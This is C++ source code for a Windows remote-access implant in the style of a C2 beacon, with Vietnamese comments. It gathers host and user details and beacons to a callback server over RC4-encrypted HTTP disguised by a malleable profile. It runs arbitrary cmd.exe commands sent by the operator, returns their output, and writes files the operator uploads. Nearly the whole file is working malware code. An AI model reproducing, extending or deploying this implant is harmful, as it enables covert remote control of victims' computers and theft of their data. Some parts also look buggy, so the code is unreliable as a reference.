#define _WIN32_WINNT 0x0601
#include <winsock2.h>
#include <windows.h>
#include <lmcons.h>
#include <direct.h>
#include <ws2tcpip.h>
#include "config.h"
#include <iostream>
#include <filesystem>
#include <ctime>
#include "json.hpp"
#include "crypt.h"
#include <cstdio>
#include <fstream>
#include <thread>
#pragma comment(lib, "Ws2_32.lib")
namespace fs = std::filesystem;
using namespace std;
using json = nlohmann::json;
#include <psapi.h> 
#include "main.h"
#include "openmalleable.h"
#define BUFFER_SIZE 25*1024*1024

std::string generate_random_string(int length);

bool first_time = true;
bool should_terminate = false;
string enc_key = generate_random_string(32);

std::string win_base64_encode(const std::string& in) {
    std::string out;
    const std::string b64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    int val = 0, valb = -6;
    for (unsigned char c : in) {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0) {
            out.push_back(b64[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) out.push_back(b64[((val << 8) >> (valb + 8)) & 0x3F]);
    while (out.size() % 4) out.push_back('=');
    return out;
}

string base64_decode(const string& in) {
    string out;
    vector<int> T(256, -1);
    for (int i = 0; i < 64; i++) T["ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"[i]] = i;

    int val = 0, valb = -8;
    for (unsigned char c : in) {
        if (T[c] == -1) continue;
        val = (val << 6) + T[c];
        valb += 6;
        if (valb >= 0) {
            out.push_back((val >> valb) & 0xFF);
            valb -= 8;
        }
    }
    return out;
}

void cmd_upload(const json& task, json *result) {
    json sub_result;

    sub_result["command"] = "upload";
    sub_result["status"] = "successful";

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"] = sub_result.dump();

    result->push_back(task_data); 

}

std::string ConsoleToUTF8(const std::string& input) {
    if (input.empty()) return "";

    UINT cp = GetConsoleOutputCP();
    if (cp == 0) cp = CP_OEMCP;

    int wlen = MultiByteToWideChar(cp, 0, input.c_str(), -1, NULL, 0);
    if (wlen <= 0) return "";
    std::wstring wstr(wlen, 0);
    MultiByteToWideChar(cp, 0, input.c_str(), -1, &wstr[0], wlen);

    int ulen = WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, NULL, 0, NULL, NULL);
    if (ulen <= 0) return "";
    std::string utf8str(ulen - 1, 0);
    WideCharToMultiByte(CP_UTF8, 0, wstr.c_str(), -1, &utf8str[0], ulen, NULL, NULL);

    return utf8str;
}

void cmd_run(const json& task, json* result) {

    std::string executable = "cmd.exe /c";
    if (task.contains("executable") && !task["executable"].is_null() && !task["executable"].get<std::string>().empty()) {
        executable = task["executable"].get<std::string>();
    }

    std::string args = "";
    if (task.contains("args") && !task["args"].is_null()) {
        args = task["args"].get<std::string>();
    }

    // Ghép lệnh hoàn chỉnh và ép UTF-8 (chcp 65001) cho CMD
    std::string cmd = executable + " " + args + " 2>&1";
    if (executable.find("cmd.exe") != std::string::npos) {
        cmd = "cmd.exe /c chcp 65001 > nul && " + (args.empty() ? "" : args) + " 2>&1";
    }

    std::string raw_output;
    int exit_code = -1;

    FILE* raw_pipe = _popen(cmd.c_str(), "r");
    if (raw_pipe != nullptr) {
        std::array<char, 512> buffer;
        while (fgets(buffer.data(), buffer.size(), raw_pipe) != nullptr) {
            raw_output += buffer.data();
        }
        exit_code = _pclose(raw_pipe); // Lấy exit status và đóng pipe trong 1 lần chạy
    }

    // Chuyển đổi output thu được sang UTF-8 chuẩn
    std::string utf8_output = ConsoleToUTF8(raw_output);

    json j;
    j["command"] = task.contains("command") ? task["command"] : "run";
    j["executable"] = executable;
    j["args"] = args;
    j["stdout"] = utf8_output;
    j["exit_code"] = exit_code;

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"] = j.dump();

    result->push_back(task_data);

    // return result;
}





void cmd_pwd(const json& task, json* result) {
    json sub_result;

    sub_result["command"] = "pwd";
    
    char cwd[MAX_PATH]; 
    
    if (GetCurrentDirectoryA(MAX_PATH, cwd) != 0) {
        sub_result["path"] = std::string(cwd);
    } else {
        sub_result["path"] = "unknown";
    }

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = sub_result.dump();

    result->push_back(task_data); 
    // cout << "RESULT COMMAND: " << result->dump() << endl;
    // return result;
}



void cmd_terminate(const json& task, json *result) {
    json sub_result;
    should_terminate = true;
    sub_result["command"] = "terminate";

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = sub_result.dump();

    result->push_back(task_data); 

    // return result;
}







void cmd_cd(const json& task, json *result) {
    json j;
    j["command"] = "cd";

    std::string path = ".";
    if (task.contains("path") && !task["path"].is_null() && !task["path"].get<std::string>().empty()) {
        path = task["path"].get<std::string>();
    }
    if (!fs::exists(path) || !fs::is_directory(path)) {
        j["error"] = "Directory not found: " + path;
    } 
    else {
        // try {
        std::string current_directory = fs::absolute(path).string();
        
        fs::current_path(current_directory);
        
        j["path"] = current_directory;
        // } 
        // catch (const fs::filesystem_error& e) {
        //     j["error"] = e.what();
        // }
    }

    json task_data;
    task_data["task_id"] = task["task_id"];
    task_data["output"]  = j.dump();
    // Đẩy object này vào mảng result
    result->push_back(task_data); 

    // return result;
}

std::string generate_random_string(int length) {
    const std::string charset = "abcdef0123456789";
    std::string result;
    result.reserve(length);

    static bool seeded = false;
    if (!seeded) {
        srand(static_cast<unsigned int>(time(NULL)));
        seeded = true;
    }

    for (size_t i = 0; i < length; ++i) {
        result += charset[rand() % charset.length()];
    }

    return result;
}

std::string get_internal_ip() {
    std::string ip_address = "127.0.0.1"; // Mặc định nếu lỗi thì trả về localhost

    // 1. Khởi tạo Winsock
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return ip_address;
    }

    // 2. Lấy tên máy tính (Hostname)
    char hostname[256];
    if (gethostname(hostname, sizeof(hostname)) == SOCKET_ERROR) {
        WSACleanup();
        return ip_address;
    }

    // 3. Cấu hình bộ lọc để chỉ lấy IPv4
    struct addrinfo hints, *res = NULL;
    ZeroMemory(&hints, sizeof(hints));
    hints.ai_family = AF_INET;       // Chỉ lấy IPv4 (Muốn lấy cả IPv6 thì đổi thành AF_UNSPEC)
    hints.ai_socktype = SOCK_STREAM;

    // 4. Tra cứu thông tin địa chỉ từ Hostname
    if (getaddrinfo(hostname, NULL, &hints, &res) == 0) {
        struct addrinfo* ptr = res;
        
        // Duyệt qua danh sách các IP tìm được
        while (ptr != NULL) {
            struct sockaddr_in* sockaddr_ipv4 = (struct sockaddr_in*)ptr->ai_addr;
            
            // Chuyển đổi dữ liệu nhị phân IP thành chuỗi text (Ví dụ: 192.168.1.X)
            char ip_str[INET_ADDRSTRLEN];
            if (inet_ntop(AF_INET, &(sockaddr_ipv4->sin_addr), ip_str, INET_ADDRSTRLEN) != NULL) {
                std::string temp_ip(ip_str);
                
                // Bỏ qua địa chỉ loopback nội bộ 127.0.0.1 nếu máy có IP mạng khác
                if (temp_ip != "127.0.0.1") {
                    ip_address = temp_ip;
                    break; // Lấy cái IP hợp lệ đầu tiên (thường là mạng LAN dây hoặc Wifi)
                }
            }
            ptr = ptr->ai_next;
        }
        freeaddrinfo(res);
    }

    // 5. Dọn dẹp Winsock
    WSACleanup();
    return ip_address;
}

std::string get_process_name() {
    char buffer[MAX_PATH] = { 0 };
    
    // Lấy handle của process hiện tại
    HANDLE hProcess = GetCurrentProcess();
    
    // Lấy tên của process (module chính)
    // Tham số NULL ở vị trí thứ 2 nghĩa là lấy module base (file .exe chính)
    if (GetModuleBaseNameA(hProcess, NULL, buffer, MAX_PATH) > 0) {
        return std::string(buffer);
    }
    
    return "Unknown_Process";
}

std::string get_hostname() {
    char name[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(name);
    if (GetComputerNameA(name, &size))
        return name;
    return "unknown";
}

std::string get_username() {
    char user[UNLEN + 1];
    DWORD size = UNLEN + 1;
    if (GetUserNameA(user, &size))
        return user;
    return "unknown";
}



struct AgentConfig {
    std::string callback_host;
    std::string callback_port;
    std::string callback_path;
    std::string agent_watermark;
    std::string encrypt_key;
};

DWORD WINAPI main_agent(LPVOID lpParam)
{
    AgentConfig config = {
        .callback_host    = getHost(),
        .callback_port    = getPort(),
        .callback_path    = getPath(),
        .agent_watermark  = getWatermark(),
        .encrypt_key      = getEncryptKey()
    };
    int use_https = 0;

    string beat = config.agent_watermark + generate_random_string(10);
    string myprofile = getProfile();
    string decodeprofile = base64_decode(myprofile);
    char *profilebyte = decodeprofile.data();
    malleable_profile_t* profile = malleable_profile_parse(profilebyte);
    free(profilebyte);  /* Done with file content */
    
    if (!profile) {
        return 1;
    }

    // std::vector<uint8_t> bytesprofile(decodeprofile.begin(), decodeprofile.end());
    int sleep_time = 3;
    int jitter_percent = 10;
    json init;
    init["hostname"] = get_hostname();
    init["username"] = get_username();
    init["internal_ip"] = get_internal_ip();
    init["process"] = get_process_name();
    init["pid"] = GetCurrentProcessId();
    init["domain"] = "";
    init["sleep"] = sleep_time;
    init["jitter"] = jitter_percent;
    init["session_key"] = enc_key;

    while (!should_terminate)
    {
        json res;
        res["beat"] = beat;
        res["init"] = init;
        string json_body = res.dump();
        EncryptRC4(reinterpret_cast<unsigned char*>(&json_body[0]), json_body.length(), reinterpret_cast<unsigned char*>(const_cast<char*>(getEncryptKey().c_str())), getEncryptKey().length());
        json_body = win_base64_encode(json_body);
        uint8_t* tasks = NULL;
        size_t tasks_len = 0;
        malleable_error_t err = malleable_callback_get(
            profile,
            NULL,
            config.callback_host.c_str(),
            std::stoi(config.callback_port),
            use_https,
            reinterpret_cast<uint8_t*>(&json_body[0]),
            json_body.length(),
            &tasks,
            &tasks_len
        );
        if (err != MALLEABLE_SUCCESS) {
            fprintf(stderr, "[Agent] GET callback failed: %s\n", malleable_error_string(err));

        }
        json result = json::array(); 
        if (tasks_len == 0)
        {
            
        }
        else
        {

            std::string tasks_str(reinterpret_cast<const char*>(tasks), tasks_len);
            string tasks_decoded = base64_decode(tasks_str);

            DecryptRC4(reinterpret_cast<unsigned char*>(&tasks_decoded[0]), tasks_decoded.length(), reinterpret_cast<unsigned char*>(const_cast<char*>(enc_key.c_str())), enc_key.length());

            auto j = json::parse(tasks_decoded);

            string command = j["tasks"][0]["command"];

            if (command == "pwd")
            {
                cmd_pwd(j["tasks"][0], &result);
            }
            else if (command == "cd")
            {
                cmd_cd(j["tasks"][0], &result);
            }
            else if (command == "terminate")
            {
                cmd_terminate(j["tasks"][0], &result);
            }
            else if (command == "run")
            {
                cmd_run(j["tasks"][0], &result);
            }
            else if (command == "upload")
            {
                char cwd[MAX_PATH]; 
                GetCurrentDirectoryA(MAX_PATH, cwd);
                string target_dir = cwd;
                target_dir += "\\uploads";
            
                string file_name = j["tasks"][0]["dst"];
                string final_path = target_dir + "\\" + file_name;
                string base64_content = j["tasks"][0]["bytes"];

                string decoded_bytes = base64_decode(base64_content);
            
                fs::create_directories(target_dir);
                ofstream outfile(final_path, ios::binary);
                if (!outfile.is_open()) {
                    cout << "Error: Cannot create file at " << final_path << endl;
                } else {
                    outfile.write(reinterpret_cast<const char*>(decoded_bytes.data()), decoded_bytes.size());
                }
                outfile.close();

                // cout << "Successful, file was uploaded at : " << final_path << endl;
                cmd_upload(j["tasks"][0], &result);
            }
 
        }

        int session_num = 10000 + (rand() % 90000);
        char session_id_buf[32];
        snprintf(session_id_buf, sizeof(session_id_buf), "%d", session_num);
        uint8_t* session_id = (uint8_t*)session_id_buf;
        size_t session_id_len = strlen(session_id_buf);

        uint8_t* response = NULL;
        size_t response_len = 0;
        json res1;

        res1["beat"] = beat;
        res1["results"] = result;
        string json_bod = res1.dump();
        EncryptRC4(reinterpret_cast<unsigned char*>(&json_bod[0]), json_bod.length(), reinterpret_cast<unsigned char*>(const_cast<char*>(getEncryptKey().c_str())), getEncryptKey().length());
        json_bod = win_base64_encode(json_bod);
        err = malleable_callback_post(
            profile,
            NULL,
            config.callback_host.c_str(),
            std::stoi(config.callback_port),
            use_https,
            session_id,
            session_id_len,
            reinterpret_cast<uint8_t*>(&json_bod[0]),
            json_bod.length(),
            &response,
            &response_len);
        
        if (err != MALLEABLE_SUCCESS) {
            free(tasks);
            malleable_profile_free(profile);
            return 1;
        }
        Sleep(sleep_time * 1000);
    }
    return 0;
}

